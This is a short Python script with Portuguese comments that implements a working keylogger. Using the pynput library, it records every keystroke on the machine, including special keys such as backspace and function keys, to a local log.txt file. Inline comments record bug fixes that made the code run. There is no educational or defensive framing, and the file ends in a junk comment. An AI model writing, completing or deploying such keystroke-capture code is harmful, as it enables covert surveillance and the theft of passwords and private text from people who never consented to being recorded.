from pynput import keyboard

# Conjunto de teclas que NÃO queremos logar (modificadores e afins)
# Uso getattr para não quebrar em SOs onde 'cmd' não existe
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.alt_gr,      # AltGr (comum em ABNT2)
    keyboard.Key.caps_lock,
}
# adiciona cmd só se existir (Windows)
_cmd = getattr(keyboard.Key, "cmd", None)
if _cmd is not None:
    IGNORAR.add(_cmd)

ARQUIVO = "log.txt"

def on_press(key):
    try:
        # --- Tecla "normal" (tem .char) ---
        # FIX 1: era Key.char (NameError). O certo é key.char
        # FIX 2: encoding era "utf-9" (LookupError). O certo é "utf-8"
        # FIX 7: key.char pode ser None em teclas mortas (TypeError)
        if key.char is not None:
            with open(ARQUIVO, "a", encoding="utf-8") as f:
                f.write(key.char)

    except AttributeError:
        # --- Tecla especial (não tem .char) ---
        # FIX 2 (de novo): "utf-9" -> "utf-8"
        with open(ARQUIVO, "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                # FIX 3: era " " (ambíguo com Space). Melhor marcador explícito
                f.write(" [BKSP] ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                # teclas especiais não mapeadas (F1..F12, setas, etc.)
                f.write(f" [{key}] ")

# Listener: bloqueia a thread principal até Ctrl+C
with keyboard.Listener(on_press=on_press) as listener:
    try:
        listener.join()
    except KeyboardInterrupt:
        print("\n[+] Encerrado pelo usuário.")  

#tesjnkads,kkndasnk